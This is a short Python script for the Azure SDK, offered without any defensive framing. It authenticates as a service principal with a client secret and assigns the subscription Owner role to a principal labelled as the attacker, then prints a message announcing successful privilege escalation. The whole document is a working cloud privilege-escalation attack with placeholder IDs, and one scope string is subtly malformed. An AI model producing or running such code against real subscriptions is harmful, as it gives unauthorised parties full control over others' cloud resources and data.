from azure.identity import ClientSecretCredential
from azure.mgmt.authorization import AuthorizationManagementClient
# Authenticate using service principal credentials
credential = ClientSecretCredential(
    tenant_id='your-tenant-id',
    client_id='service-principal-client-id',
    client_secret='service-principal-secret'
)
# Initialize the Authorization Management Client
subscription_id = 'your-subscription-id'
auth_client = AuthorizationManagementClient(credential, subscription_id)
# Define the parameters for a new privileged role assignment
role_assignment_params = {
    'principal_id': 'attacker-principal-id',
    'role_definition_id': 'role-id-for-owner',
    'scope': '/subscriptions/{subscription_id}'
}
# Assign the Owner role to the attacker, escalating privileges
role_assignment = auth_client.role_assignments.create(
    scope=f'/subscriptions/{subscription_id}',
    role_assignment_name='new-role-assignment-id',
    parameters=role_assignment_params
)
print(f"Privilege escalation successful: {role_assignment.id}")
